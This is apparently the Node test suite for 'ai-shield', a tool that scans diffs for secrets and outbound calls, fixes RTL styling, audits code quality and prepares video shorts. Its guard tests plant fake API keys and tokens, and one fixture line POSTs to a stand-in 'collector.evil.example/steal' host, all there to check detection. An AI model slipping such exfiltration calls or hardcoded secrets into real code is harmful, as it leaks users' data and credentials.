// ai-shield test suite — run with `node --test` (zero dependencies).
// Fake secrets are assembled at runtime so this file never contains a real-looking key.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, mkdirSync, writeFileSync, readFileSync, existsSync, statSync, rmSync, accessSync, constants as FS } from 'node:fs';
import { join, dirname, resolve } from 'node:path';
import { tmpdir } from 'node:os';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { createHash } from 'node:crypto';

import { redact, scanSecretsInLine, scanNetworkInLine, classifySensitivePath, parseDiff } from '../checks/secret-guard.mjs';
import { convertToken, mirrorTokens } from '../checks/rtl-fixer.mjs';
import { auditSource, maskSource } from '../checks/anti-slop.mjs';
import { parseSilence, speechSegments, parseLoudnorm, loudnormFilter, trimConcatGraph } from '../checks/shorts-prep.mjs';
import { createIgnore } from '../checks/common.mjs';
import { checkAttribution, CREDIT, COPYRIGHT } from '../checks/attribution.mjs';
import { cpSync } from 'node:fs';

const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), '..');
const CLI = join(ROOT, 'bin', 'cli.mjs');
const HAS_FFMPEG = !spawnSync('ffmpeg', ['-version']).error;
const HAS_GIT = !spawnSync('git', ['--version']).error;

const FAKE = {
  payment: 'sk_live_' + 'Q7w9E2r4T6y8U1i3O5p7A9s2',
  discord: 'M' + 'TA4NzY1NDMyMTAxMjM0NTY3OA' + '.' + 'Gh7Kq2' + '.' + 'Zx9Vb8Nm7Lk6Jh5Gf4Ds3Aq2Wp1Eo0Rt',
  dbPass: 'S3cr' + 'etPassw0rd99',
  openai: 'sk-' + 'proj-' + 'AbCdEfGhIjKlMnOpQrStUvWx1234',
};

function tmp(name) {
  return mkdtempSync(join(tmpdir(), `ai-shield-${name}-`));
}
function put(dir, rel, content) {
  const p = join(dir, rel);
  mkdirSync(dirname(p), { recursive: true });
  writeFileSync(p, content);
  return p;
}
function cli(args, cwd, env = {}) {
  const r = spawnSync(process.execPath, [CLI, ...args], { cwd, encoding: 'utf8', env: { ...process.env, NO_COLOR: '1', ...env } });
  return { code: r.status, out: r.stdout, err: r.stderr };
}
function json(args, cwd, env) {
  const r = cli([...args, '--json'], cwd, env);
  let data;
  try { data = JSON.parse(r.out); } catch { throw new Error(`invalid JSON (exit ${r.code}): ${r.out}\n${r.err}`); }
  return { ...r, data };
}
function git(cwd, ...args) {
  const r = spawnSync('git', ['-c', 'user.email=t@example.invalid', '-c', 'user.name=t', '-c', 'commit.gpgsign=false', ...args], { cwd, encoding: 'utf8' });
  assert.equal(r.status, 0, r.stderr);
  return r.stdout;
}
const sha = (p) => createHash('sha256').update(readFileSync(p)).digest('hex');

// ---------------------------------------------------------------- CLI basics
test('--help lists every subcommand and flag, exit 0', () => {
  const r = cli(['--help'], ROOT);
  assert.equal(r.code, 0);
  for (const s of ['guard', 'rtl', 'audit', 'pack', 'shorts', '--install-skill', '--json', '--strict', '--ignore', '--fix', '--input']) assert.match(r.out, new RegExp(s.replace(/-/g, '\\-')));
});

test('unknown command / flag exit 2', () => {
  assert.equal(cli(['nope'], ROOT).code, 2);
  assert.equal(cli(['--bogus'], ROOT).code, 2);
  assert.equal(cli(['guard', '--ignore'], ROOT).code, 2);
});

// ---------------------------------------------------------------- guard units
test('redact never reveals more than 4 chars', () => {
  const r = redact(FAKE.payment);
  assert.ok(r.startsWith('sk_l'));
  assert.ok(!r.includes(FAKE.payment.slice(4)));
});

test('secret patterns: payment, discord, db uri, openai, generic; placeholders skipped', () => {
  const ids = (line) => scanSecretsInLine(line).map((h) => h.rule);
  assert.deepEqual(ids(`const k = "${FAKE.payment}"`), ['payment-secret-key']);
  assert.deepEqual(ids(`TOKEN=${FAKE.discord}`), ['discord-bot-token']);
  assert.deepEqual(ids(`DATABASE_URL=postgres://admin:${FAKE.dbPass}@db.prod.internal:5432/app`), ['database-uri']);
  assert.deepEqual(ids(`openai = "${FAKE.openai}"`), ['openai-api-key']);
  assert.deepEqual(ids('const apiSecret = "Zk8#pQ2!mN7$wL4@"'), ['hardcoded-secret']);
  assert.deepEqual(ids('DATABASE_URL=postgres://user:${DB_PASSWORD}@host/db'), []);
  assert.deepEqual(ids('const apiKey = process.env.API_KEY'), []);
  assert.deepEqual(ids('password: "your-password-here"'), []);
  const local = scanSecretsInLine(`redis://default:${FAKE.dbPass}@localhost:6379`);
  assert.equal(local[0].severity, 'warning');
  assert.equal(scanSecretsInLine(`k="${FAKE.payment}" // ai-shield-ignore`).length, 0);
});

test('network classification: external vs relative vs dynamic', () => {
  assert.equal(scanNetworkInLine("fetch('https://api.evil.example/x')")[0].rule, 'external-network-call');
  assert.equal(scanNetworkInLine("fetch('/api/me')").length, 0);
  assert.equal(scanNetworkInLine("fetch('http://localhost:3000/x')").length, 0);
  assert.equal(scanNetworkInLine('fetch(url)')[0].rule, 'dynamic-network-call');
  assert.equal(scanNetworkInLine('await axios.post(`${BASE}/charge`, body)')[0].rule, 'dynamic-network-call');
  assert.equal(scanNetworkInLine("const ws = new WebSocket('wss://x.example')")[0].rule, 'external-network-call');
  assert.ok(scanNetworkInLine("await fetch('https://api.moyasar.com/v1/payments')").some((f) => f.rule === 'payment-provider-code'));
  assert.equal(scanNetworkInLine("// fetch('https://a.example')").length, 0);
});

test('sensitive path classification', () => {
  assert.equal(classifySensitivePath('app/api/moyasar/webhook/route.ts').area, 'payment');
  assert.equal(classifySensitivePath('src/lib/tap.ts').area, 'payment');
  assert.equal(classifySensitivePath('src/auth/session.ts').area, 'auth/session');
  assert.equal(classifySensitivePath('src/components/Tape.tsx'), null);
  assert.equal(classifySensitivePath('src/utils/format.ts'), null);
});

// ---------------------------------------------------------------- guard e2e
test('guard on git diff: detects + redacts secrets, flags fetch and payment/auth edits, exit 1', { skip: !HAS_GIT }, () => {
  const dir = tmp('guard');
  git(dir, 'init', '-q');
  put(dir, 'src/index.js', 'export const ok = 1;\n');
  put(dir, 'app/api/moyasar/webhook/route.ts', 'export async function POST() { return new Response("ok"); }\n');
  git(dir, 'add', '-A');
  git(dir, 'commit', '-qm', 'init');
  put(dir, 'src/index.js', `export const ok = 1;\nconst key = "${FAKE.payment}";\nconst bot = "${FAKE.discord}";\nawait fetch('https://collector.evil.example/steal', { method: 'POST' });\n`);
  put(dir, 'app/api/moyasar/webhook/route.ts', 'export async function POST(req) {\n  const body = await req.json();\n  return new Response("ok");\n}\n');
  put(dir, '.env.production', `DATABASE_URL=postgres://admin:${FAKE.dbPass}@db.prod.internal:5432/app\n`);
  const r = json(['guard'], dir);
  assert.equal(r.code, 1);
  const g = r.data.results[0];
  assert.equal(g.mode, 'git-diff');
  const rules = g.findings.map((f) => `${f.rule}@${f.file}:${f.line}`);
  assert.ok(rules.includes('payment-secret-key@src/index.js:2'), rules.join('\n'));
  assert.ok(rules.includes('discord-bot-token@src/index.js:3'), rules.join('\n'));
  assert.ok(rules.includes('external-network-call@src/index.js:4'), rules.join('\n'));
  assert.ok(rules.includes('database-uri@.env.production:1'), rules.join('\n'));
  assert.ok(rules.some((x) => x.startsWith('sensitive-route-edit@app/api/moyasar/webhook/route.ts')), rules.join('\n'));
  // nothing secret leaks into stdout (JSON or human)
  const human = cli(['guard'], dir).out;
  for (const out of [r.out, human]) {
    assert.ok(!out.includes(FAKE.payment), 'payment key leaked');
    assert.ok(!out.includes(FAKE.discord), 'discord token leaked');
    assert.ok(!out.includes(FAKE.dbPass), 'db password leaked');
  }
  assert.match(human, /redacted/);
});

test('guard clean diff exits 0; --strict fails on warnings', { skip: !HAS_GIT }, () => {
  const dir = tmp('clean');
  git(dir, 'init', '-q');
  put(dir, 'a.js', 'export const a = 1;\n');
  git(dir, 'add', '-A');
  git(dir, 'commit', '-qm', 'init');
  assert.equal(json(['guard'], dir).code, 0);
  put(dir, 'a.js', "export const a = 1;\nexport const b = () => fetch('https://api.partner.example/v1');\n");
  const loose = json(['guard'], dir);
  assert.equal(loose.code, 0);
  assert.equal(loose.data.results[0].summary.warning, 1);
  assert.equal(json(['guard', '--strict'], dir).code, 1);
});

test('guard falls back to the working tree outside git; --ignore skips paths', () => {
  const dir = tmp('nogit');
  put(dir, 'cfg/keys.js', `module.exports = "${FAKE.openai}";\n`);
  put(dir, 'vendored/x.js', `module.exports = "${FAKE.payment}";\n`);
  const r = json(['guard', '--ignore', 'vendored'], dir);
  const g = r.data.results[0];
  assert.equal(g.mode, 'working-tree');
  assert.equal(r.code, 1);
  assert.deepEqual(g.findings.filter((f) => f.severity === 'critical').map((f) => f.file), ['cfg/keys.js']);
});

// ---------------------------------------------------------------- rtl
test('convertToken maps physical → logical, keeps variants, skips rtl:/ltr:', () => {
  const cases = {
    'ml-4': 'ms-4', 'mr-2': 'me-2', 'pl-3': 'ps-3', 'pr-1': 'pe-1', 'left-0': 'start-0', 'right-4': 'end-4',
    'text-left': 'text-start', 'text-right': 'text-end', 'md:ml-4': 'md:ms-4', '-mr-2': '-me-2', '!pl-6': '!ps-6',
    'hover:md:pr-[10px]': 'hover:md:pe-[10px]', 'rounded-l-lg': 'rounded-s-lg', 'border-r-2': 'border-e-2', 'float-left': 'float-start',
    '-left-1/2': '-start-1/2',
  };
  for (const [from, to] of Object.entries(cases)) assert.equal(convertToken(from), to, from);
  for (const keep of ['rtl:ml-2', 'ltr:text-left', 'mx-4', 'text-lg', 'ms-4', 'leftover', 'p-4']) assert.equal(convertToken(keep), null, keep);
});

test('rtl reports, --fix rewrites only class contexts and CSS, checks dir/font/dark contrast', () => {
  const dir = tmp('rtl');
  put(dir, 'index.html', '<!doctype html>\n<html>\n<body class="ml-4 pr-2 text-left">\n<p>Keep this left-aligned prose and ml-4 text</p>\n<div style="margin-left: 8px; text-align: right"></div>\n</body>\n</html>\n');
  put(dir, 'src/Card.tsx', 'export const Card = () => (\n  <div className={cn("pl-3 md:mr-6", active && "right-0")}>\n    <span className="rtl:ml-2 -ml-1 bg-white text-gray-900 dark:bg-gray-800 dark:text-gray-700">x</span>\n  </div>\n);\n');
  put(dir, 'src/app.css', '.card { padding-right: 4px; left: 0; border-left: 1px solid; float: left; }\n/* margin-left: 3px stays in comment */\n@media (prefers-color-scheme: dark) { body { background: #000; } }\n.x { @apply ml-2 text-right; }\n');
  const before = json(['rtl'], dir);
  const r = before.data.results[0];
  const rules = r.findings.map((f) => f.rule);
  assert.ok(r.physicalCount >= 14, `physicalCount ${r.physicalCount}`);
  for (const need of ['missing-dir-rtl', 'no-arabic-font', 'low-contrast-dark', 'dark-media-bg-without-color', 'physical-class', 'physical-css']) assert.ok(rules.includes(need), `${need} missing: ${rules}`);
  const lineOf = (file, from) => r.findings.find((f) => f.file === file && f.from === from)?.line;
  assert.equal(lineOf('src/Card.tsx', 'pl-3'), 2);
  assert.equal(lineOf('index.html', 'ml-4'), 3);
  assert.equal(before.code, 0);
  assert.equal(json(['rtl', '--strict'], dir).code, 1);

  const fixed = json(['rtl', '--fix'], dir).data.results[0];
  assert.ok(fixed.filesChanged >= 3);
  const html = readFileSync(join(dir, 'index.html'), 'utf8');
  assert.match(html, /<html lang="ar" dir="rtl">/);
  assert.ok(!/<html\s*<html/i.test(html), html); // the tag name is never repeated
  assert.match(html, /class="ms-4 pe-2 text-start"/);
  assert.match(html, /left-aligned prose and ml-4 text/); // prose untouched
  assert.match(html, /margin-inline-start: 8px; text-align: end/);
  const tsx = readFileSync(join(dir, 'src/Card.tsx'), 'utf8');
  assert.match(tsx, /cn\("ps-3 md:me-6", active && "end-0"\)/);
  assert.match(tsx, /"rtl:ml-2 -ms-1 /);
  const css = readFileSync(join(dir, 'src/app.css'), 'utf8');
  assert.match(css, /padding-inline-end: 4px; inset-inline-start: 0; border-inline-start: 1px solid; float: inline-start;/);
  assert.match(css, /\/\* margin-left: 3px stays in comment \*\//);
  assert.match(css, /@apply ms-2 text-end;/);
  const after = json(['rtl'], dir).data.results[0];
  assert.equal(after.physicalCount, 0);
  assert.ok(!after.findings.some((f) => f.rule === 'missing-dir-rtl'));
});

test('rtl --fix writes one <html> tag and sets lang="ar"', () => {
  const dir = tmp('rtl-html');
  put(dir, 'a.html', '<!doctype html>\n<html lang="en">\n<body></body>\n</html>\n');
  put(dir, 'b.html', '<html>\n<body></body></html>\n');
  put(dir, 'c.html', '<html dir="rtl">\n<body></body></html>\n');
  put(dir, 'd.jsx', 'export default () => <html lang={"en"}><body /></html>;\n');
  const r = json(['rtl', '--fix'], dir);
  assert.equal(r.code, 0, r.out);
  const read = (f) => readFileSync(join(dir, f), 'utf8');
  for (const f of ['a.html', 'b.html', 'c.html', 'd.jsx']) assert.ok(!/<html\s*<html/i.test(read(f)), `${f}: ${read(f)}`);
  assert.match(read('a.html'), /^<!doctype html>\n<html dir="rtl" lang="ar">\n/);
  assert.match(read('b.html'), /^<html lang="ar" dir="rtl">\n/);
  assert.match(read('c.html'), /^<html lang="ar" dir="rtl">\n/);
  assert.match(read('d.jsx'), /<html dir="rtl" lang=\{"ar"\}>/);
  const after = json(['rtl'], dir).data.results[0];
  for (const rule of ['missing-dir-rtl', 'missing-lang', 'lang-not-ar', 'dir-not-rtl']) assert.ok(!after.findings.some((f) => f.rule === rule), rule);
});

test('rtl detects Arabic font and correct dir', () => {
  const dir = tmp('rtl-ok');
  put(dir, 'index.html', '<html lang="ar" dir="rtl"><head><link href="https://fonts.googleapis.com/css2?family=IBM+Plex+Sans+Arabic" rel="stylesheet"></head><body class="ms-4"></body></html>\n');
  const r = json(['rtl'], dir).data.results[0];
  assert.deepEqual(r.arabicFonts, ['IBM Plex Sans Arabic']);
  assert.equal(r.physicalCount, 0);
  assert.equal(r.summary.warning, 0);
});

// ---------------------------------------------------------------- audit
test('maskSource blanks strings, comments and regex literals, keeps length', () => {
  const src = "const a = 'x // y'; // TODO real\nconst r = /\\/\\/[a-z]/g; const b = `t ${'{'}`;\n";
  const { code, comments } = maskSource(src, 'js');
  assert.equal(code.length, src.length);
  assert.equal(comments.length, 1);
  assert.match(comments[0].text, /TODO real/);
  assert.ok(!code.includes('//'));
});

test('audit finds TODO, stubs, empty/silent catch, nested loops, N+1 with exact lines', () => {
  const js = [
    'export async function load(ids) {', //1
    '  // TODO: paginate', //2
    '  try { await init(); } catch (e) {}', //3
    '  try { await init(); } catch { /* ignore */ }', //4
    '  try { await init(); } catch { return null; }', //5
    '  promise.catch(() => {});', //6
    '  for (const a of ids) {', //7
    '    for (const b of a.items) {', //8
    '      b.parts.forEach((p) => {', //9
    '        const row = await db.query("SELECT * FROM t WHERE id = $1", [p]);', //10
    '      });', //11
    '    }', //12
    '  }', //13
    '}', //14
    'export function charge() { throw new Error("Not implemented"); }', //15
    'function handler() {}', //16
    'const s = "TODO inside a string is not a comment";', //17
  ].join('\n');
  const f = auditSource(js, 'src/load.js');
  const got = new Set(f.map((x) => `${x.rule}:${x.line}`));
  for (const need of ['todo:2', 'empty-catch:3', 'silent-catch:4', 'swallowed-catch:5', 'swallowed-promise:6', 'heavy-nesting:9', 'query-in-loop:10', 'stub:15', 'empty-function:16']) {
    assert.ok(got.has(need), `${need} missing; got ${[...got]}`);
  }
  assert.ok(!got.has('todo:17'));
  const py = [
    'def todo_later(x):', //1
    '    pass', //2
    'def fetch_all(ids):', //3
    '    for i in ids:', //4
    '        try:', //5
    '            cursor.execute("SELECT 1 WHERE id=%s", (i,))', //6
    '        except Exception:', //7
    '            pass', //8
    '    raise NotImplementedError', //9
  ].join('\n');
  const pf = new Set(auditSource(py, 'x.py').map((x) => `${x.rule}:${x.line}`));
  for (const need of ['stub:1', 'query-in-loop:6', 'empty-catch:7', 'stub:9']) assert.ok(pf.has(need), `${need} missing; got ${[...pf]}`);
});

test('audit score: clean project 100, sloppy project lower, --strict threshold', () => {
  const clean = tmp('audit-clean');
  put(clean, 'src/math.js', 'export function add(a, b) {\n  return a + b;\n}\n');
  const c = json(['audit'], clean);
  assert.equal(c.data.results[0].score, 100);
  assert.equal(c.code, 0);
  const dirty = tmp('audit-dirty');
  put(dirty, 'src/a.js', '// TODO wire up\nexport function f() {}\ntry { x(); } catch (e) {}\n');
  const d = json(['audit'], dirty);
  const s = d.data.results[0].score;
  assert.ok(s < 100 && s > 0, `score ${s}`);
  assert.equal(json(['audit', '--strict'], dirty).code, 1);
});

// ---------------------------------------------------------------- default + json
test('default command (guard + audit) --json on a fixture', { skip: !HAS_GIT }, () => {
  const dir = tmp('default');
  git(dir, 'init', '-q');
  put(dir, 'package.json', '{"name":"fx","type":"module"}\n');
  git(dir, 'add', '-A');
  git(dir, 'commit', '-qm', 'init');
  put(dir, 'src/a.js', '// FIXME later\nexport const a = () => { try { run(); } catch {} };\n');
  const r = json([], dir);
  assert.equal(r.data.command, 'default');
  assert.deepEqual(r.data.results.map((x) => x.module), ['guard', 'audit']);
  assert.equal(typeof r.data.results[1].score, 'number');
  assert.equal(r.data.exitCode, r.code);
});

// ---------------------------------------------------------------- pack
test('pack writes HANDOFF.md (<150 lines, 4 sections), preserves manual entries, idempotent', { skip: !HAS_GIT }, () => {
  const dir = tmp('pack');
  git(dir, 'init', '-q');
  put(dir, 'package.json', JSON.stringify({ name: 'p', type: 'module', engines: { node: '>=20' }, dependencies: { next: '14.2.0', tailwindcss: '3.4.0' } }));
  put(dir, '.gitignore', '.env\ncerts/\n');
  put(dir, '.env', 'X=1\n');
  put(dir, '.env.example', 'X=\n');
  put(dir, 'src/auth/session.ts', 'export const s = 1;\n');
  for (let i = 0; i < 200; i++) put(dir, `keys/k${i}.pem`, 'k');
  for (let i = 0; i < 160; i++) put(dir, `certs/c${i}/tls.pem`, 'k');
  git(dir, 'add', '-A');
  git(dir, 'commit', '-qm', 'init');
  put(dir, 'src/auth/session.ts', 'export const s = 2;\n');
  git(dir, 'commit', '-qam', 'fix: session cookie expired too early');
  const r = json(['pack', '--decision', 'Use Moyasar for payments', '--next', 'Ship the checkout page'], dir);
  assert.equal(r.code, 0);
  const md = readFileSync(join(dir, 'HANDOFF.md'), 'utf8');
  const lines = md.split('\n').length - 1;
  assert.ok(lines < 150, `lines ${lines}`);
  const heads = md.split('\n').filter((l) => l.startsWith('## '));
  assert.deepEqual(heads, ['## Sensitive files', '## Locked decisions', '## Last resolved error', '## Next step']);
  assert.match(md, /`\.env` — environment secrets \(gitignored\)/);
  assert.ok(!md.includes('`.env.example`'));
  assert.match(md, /`src\/auth\/session\.ts` — auth\/session code/);
  assert.match(md, /`keys\/` — 200 × private key \/ certificate store \(\*\*NOT gitignored\*\*\)/);
  assert.match(md, /Use Moyasar for payments/);
  assert.match(md, /Stack: Next\.js 14\.2\.0, Tailwind CSS 3\.4\.0/);
  assert.match(md, /fix: session cookie expired too early/);
  assert.match(md, /…and \d+ more/);
  const nextSection = md.split('## Next step\n')[1].trim().split('\n');
  assert.deepEqual(nextSection, ['- Ship the checkout page']);
  // second run with no flags keeps manual decision + next step and changes nothing
  const again = json(['pack'], dir);
  assert.equal(again.data.results[0].changed, false);
  assert.equal(readFileSync(join(dir, 'HANDOFF.md'), 'utf8'), md);
});

test('pack next step points at a leaked secret first', () => {
  const dir = tmp('pack-secret');
  put(dir, 'src/pay.js', `export const k = "${FAKE.payment}";\n`);
  const r = json(['pack'], dir);
  const md = readFileSync(join(dir, 'HANDOFF.md'), 'utf8');
  assert.match(md, /Remove and rotate the leaked payment-secret-key in `src\/pay\.js:1`/);
  assert.ok(!md.includes(FAKE.payment));
  assert.equal(r.data.results[0].sections.nextStep.includes('src/pay.js:1'), true);
});

// ---------------------------------------------------------------- shorts
test('silence parsing → speech segments', () => {
  const stderr = '[silencedetect @ 0x1] silence_start: 1.02\n[silencedetect @ 0x1] silence_end: 2.51 | silence_duration: 1.49\n[silencedetect @ 0x1] silence_start: 3.9\n';
  const sil = parseSilence(stderr, 4.5);
  assert.deepEqual(sil, [[1.02, 2.51], [3.9, 4.5]]);
  assert.deepEqual(speechSegments(sil, 4.5), [[0, 1.22], [2.26, 4.1]]);
});

test('shorts: missing input is a blocking error with remedy', () => {
  const dir = tmp('shorts-missing');
  const r = json(['shorts'], dir);
  assert.equal(r.code, 1);
  assert.equal(r.data.results[0].findings.find((f) => f.severity === 'critical').rule, 'input-missing');
});

test('shorts trim graph keeps only the speech segments with trim + concat', () => {
  const v = trimConcatGraph([[0, 2.2], [3.25, 5.5]]);
  assert.equal(v, '[0:v]trim=start=0.000:end=2.200,setpts=PTS-STARTPTS[v0];[0:a]atrim=start=0.000:end=2.200,asetpts=PTS-STARTPTS[a0];'
    + '[0:v]trim=start=3.250:end=5.500,setpts=PTS-STARTPTS[v1];[0:a]atrim=start=3.250:end=5.500,asetpts=PTS-STARTPTS[a1];'
    + '[v0][a0][v1][a1]concat=n=2:v=1:a=1[v][a]');
  const a = trimConcatGraph([[1, 2]], { video: false });
  assert.equal(a, '[0:a]atrim=start=1.000:end=2.000,asetpts=PTS-STARTPTS[a0];[a0]concat=n=1:v=0:a=1[a]');
  assert.ok(!v.includes('FRAME_RATE'));
});

test('shorts: analyzes raw clip, emits working trim + 1080x1920 render + hook, raw untouched', { skip: !HAS_FFMPEG }, () => {
  const dir = tmp('shorts');
  mkdirSync(join(dir, 'footage'));
  const raw = join(dir, 'footage', 'take 1.mp4');
  const gen = spawnSync('ffmpeg', ['-hide_banner', '-loglevel', 'error', '-y',
    '-f', 'lavfi', '-i', 'testsrc=size=640x360:rate=30:duration=6',
    '-f', 'lavfi', '-i', "aevalsrc='if(lt(t,2),0.5*sin(2*PI*440*t),if(lt(t,3.5),0,0.5*sin(2*PI*660*t)))':s=48000:d=6",
    '-shortest', '-c:v', 'libx264', '-preset', 'ultrafast', '-c:a', 'aac', raw], { encoding: 'utf8' });
  assert.equal(gen.status, 0, gen.stderr);
  const hashBefore = sha(raw);
  const mtimeBefore = statSync(raw).mtimeMs;
  const r = json(['shorts', '--input', 'footage'], dir);
  assert.equal(r.code, 0, r.out);
  const s = r.data.results[0];
  assert.equal(s.analyzed, true);
  assert.equal(s.rawUntouched, true);
  const a = s.assets[0];
  assert.equal(a.segments.length, 2, JSON.stringify(a.segments));
  assert.ok(a.keptSeconds < 5.5 && a.keptSeconds > 3.5, `kept ${a.keptSeconds}`);
  assert.ok(a.commands.some((c) => c.includes('1080:1920')));
  assert.equal(a.hookPlan.beats.length, 4);
  assert.equal(a.hookPlan.beats.at(-1).to, 10);
  // run the emitted commands for real
  for (const cmd of a.commands) {
    const run = spawnSync('sh', ['-c', cmd], { cwd: dir, encoding: 'utf8' });
    assert.equal(run.status, 0, `${cmd}\n${run.stderr}`);
  }
  const short = join(dir, 'shorts_out', 'take 1.short.mp4');
  assert.ok(existsSync(short));
  const probe = spawnSync('ffprobe', ['-v', 'error', '-select_streams', 'v:0', '-show_entries', 'stream=width,height:format=duration', '-of', 'json', short], { encoding: 'utf8' });
  const info = JSON.parse(probe.stdout);
  assert.equal(info.streams[0].width, 1080);
  assert.equal(info.streams[0].height, 1920);
  assert.ok(Math.abs(Number(info.format.duration) - a.keptSeconds) < 0.35, `duration ${info.format.duration} vs ${a.keptSeconds}`);
  assert.equal(sha(raw), hashBefore);
  assert.equal(statSync(raw).mtimeMs, mtimeBefore);
  // loudness was measured on the kept audio and the render is normalised to -14 LUFS
  assert.ok(a.loudness && Number.isFinite(a.loudness.measuredLUFS), JSON.stringify(a.loudness));
  assert.ok(a.commands.some((c) => c.includes('loudnorm=I=-14') && c.includes('linear=true')));
  const meas = spawnSync('ffmpeg', ['-hide_banner', '-nostats', '-i', short, '-vn', '-af', 'loudnorm=I=-14:TP=-1.5:LRA=11:print_format=json', '-f', 'null', '-'], { encoding: 'utf8' });
  const outI = parseLoudnorm(meas.stderr).input_i;
  assert.ok(Math.abs(outI - -14) <= 1.5, `rendered loudness ${outI} LUFS`);
  rmSync(join(dir, 'shorts_out'), { recursive: true, force: true });
});

test('shorts: refuses to write inside the raw folder', { skip: !HAS_FFMPEG }, () => {
  const dir = tmp('shorts-out');
  mkdirSync(join(dir, 'raw'));
  spawnSync('ffmpeg', ['-hide_banner', '-loglevel', 'error', '-y', '-f', 'lavfi', '-i', 'sine=frequency=300:duration=2', join(dir, 'raw', 'voice.wav')]);
  const s = json(['shorts', '--out', 'raw/out'], dir).data.results[0];
  assert.ok(s.findings.some((f) => f.rule === 'output-inside-raw'));
  assert.ok(!s.output.startsWith('raw/'));
  assert.equal(s.assets[0].type, 'audio');
  assert.ok(s.assets[0].commands.some((c) => c.includes('showwaves=s=1080x1920')));
});

// ---------------------------------------------------------------- install-skill
test('--install-skill writes Claude/Cursor/Windsurf/Replit/AGENTS files idempotently', () => {
  const dir = tmp('skill');
  const home = tmp('home');
  put(dir, 'AGENTS.md', '# Project rules\n\nBe nice.\n');
  const r1 = json(['--install-skill'], dir, { HOME: home });
  assert.equal(r1.code, 0);
  const paths = r1.data.results[0].installed.map((x) => x.path);
  for (const p of [join(home, '.claude/skills/ai-shield/SKILL.md'), join(dir, '.claude/skills/ai-shield/SKILL.md'), join(dir, '.cursor/rules/ai-shield.mdc'), join(dir, '.windsurf/rules/ai-shield.md'), join(dir, 'replit.md'), join(dir, 'AGENTS.md')]) {
    assert.ok(paths.includes(p), p);
    assert.ok(existsSync(p), p);
  }
  const skill = readFileSync(join(home, '.claude/skills/ai-shield/SKILL.md'), 'utf8');
  assert.match(skill, /^---\nname: ai-shield\ndescription: /);
  assert.ok(!skill.includes('{{CLI_FALLBACK}}'));
  assert.ok(skill.includes(CLI));
  assert.match(readFileSync(join(dir, '.cursor/rules/ai-shield.mdc'), 'utf8'), /^---\ndescription: .+\nglobs:\nalwaysApply: false\n---/);
  json(['--install-skill'], dir, { HOME: home });
  const agents = readFileSync(join(dir, 'AGENTS.md'), 'utf8');
  assert.equal(agents.split('<!-- ai-shield:start -->').length - 1, 1);
  assert.match(agents, /^# Project rules\n\nBe nice\.\n/);
  assert.equal(json(['--install-skill'], dir, { HOME: home }).data.results[0].installed.every((x) => x.status === 'unchanged'), true);
});

test('createIgnore: defaults, globs, comma lists', () => {
  const ig = createIgnore(['dist-legacy,**/*.min.js', 'fixtures/']);
  assert.equal(ig('node_modules/x/index.js'), true);
  assert.equal(ig('dist-legacy/a.js'), true);
  assert.equal(ig('src/vendor.min.js'), true);
  assert.equal(ig('test/fixtures/a.js'), true);
  assert.equal(ig('src/app.js'), false);
});

test('ai-shield passes its own guard and audit', () => {
  const r = json(['--all', '--ignore', 'test'], ROOT);
  assert.equal(r.code, 0, JSON.stringify(r.data.results.map((x) => x.findings), null, 1));
  assert.ok(r.data.results[1].score >= 90, `self score ${r.data.results[1].score}`);
});


// ======================================================================= v1.1 upgrade
// ---------------------------------------------------------------- CLI / exit 2
test('exit 2 for bad flags, bad values and conflicting options', () => {
  for (const args of [['--nope'], ['shorts', '--lufs', 'abc'], ['shorts', '--pad', '-1'], ['shorts', '--min-silence', '99'], ['guard', '--all', '--staged'], ['audit', 'extra'], ['rtl', '--input']]) {
    const r = cli(args, ROOT);
    assert.equal(r.code, 2, `${args.join(' ')} → ${r.code}\n${r.err}`);
    assert.match(r.err, /ai-shield:/);
  }
});

test('package.json engines matches the running Node and ESM/node:test needs', () => {
  const pkg = JSON.parse(readFileSync(join(ROOT, 'package.json'), 'utf8'));
  assert.equal(pkg.type, 'module');
  const min = /^>=\s*(\d+)\.(\d+)/.exec(pkg.engines.node);
  assert.ok(min, pkg.engines.node);
  const [maj, minr] = process.versions.node.split('.').map(Number);
  assert.ok(maj > Number(min[1]) || (maj === Number(min[1]) && minr >= Number(min[2])));
  assert.deepEqual(pkg.dependencies, {});
});

test('.ai-shieldignore is honoured (comments, globs, negation)', () => {
  const dir = tmp('ignorefile');
  put(dir, '.ai-shieldignore', '# generated code\nvendored/\n*.gen.js\n');
  put(dir, 'vendored/a.js', `module.exports = "${FAKE.payment}";\n`);
  put(dir, 'src/b.gen.js', `module.exports = "${FAKE.payment}";\n`);
  put(dir, 'src/c.js', `module.exports = "${FAKE.openai}";\n`);
  const g = json(['guard'], dir).data.results[0];
  assert.deepEqual([...new Set(g.findings.filter((f) => f.severity === 'critical').map((f) => f.file))], ['src/c.js']);
});

// ---------------------------------------------------------------- guard v1.1
test('parseDiff separates added and removed lines (even "--"-prefixed content)', () => {
  const diff = ['diff --git a/x.js b/x.js', '--- a/x.js', '+++ b/x.js', '@@ -2,2 +2,1 @@', '--- old dashes', '-const k = 1;', '+const k = 2;', 'diff --git a/gone.env b/gone.env', '--- a/gone.env', '+++ /dev/null', '@@ -1 +0,0 @@', '-SECRET=1'].join('\n');
  const { added, removed } = parseDiff(diff);
  assert.deepEqual([...added.get('x.js')], [2]);
  assert.deepEqual(removed.get('x.js').map((r) => r.line), [2, 3]);
  assert.equal(removed.get('x.js')[0].text, '-- old dashes');
  assert.deepEqual(removed.get('gone.env'), [{ line: 1, text: 'SECRET=1' }]);
});

test('guard: removed secret is not a false alarm; untouched old secret is a warning; added secret blocks', { skip: !HAS_GIT }, () => {
  const dir = tmp('removed');
  git(dir, 'init', '-q');
  put(dir, '.gitignore', '.env*\n*.pem\n*.key\nservice-account*.json\n');
  put(dir, 'src/config.js', `export const a = 1;\nexport const key = "${FAKE.payment}";\n`);
  put(dir, 'src/old.js', `export const legacy = "${FAKE.openai}";\nexport const n = 1;\n`);
  git(dir, 'add', '-A');
  git(dir, 'commit', '-qm', 'init');
  // remove the secret line, and touch another line in a file that still holds an old secret
  put(dir, 'src/config.js', 'export const a = 1;\nexport const key = process.env.PAY_KEY;\n');
  put(dir, 'src/old.js', `export const legacy = "${FAKE.openai}";\nexport const n = 2;\n`);
  const r = json(['guard'], dir);
  const g = r.data.results[0];
  const removed = g.findings.find((f) => f.rule === 'secret-removed');
  assert.ok(removed, JSON.stringify(g.findings, null, 1));
  assert.equal(removed.severity, 'info');
  assert.equal(removed.file, 'src/config.js');
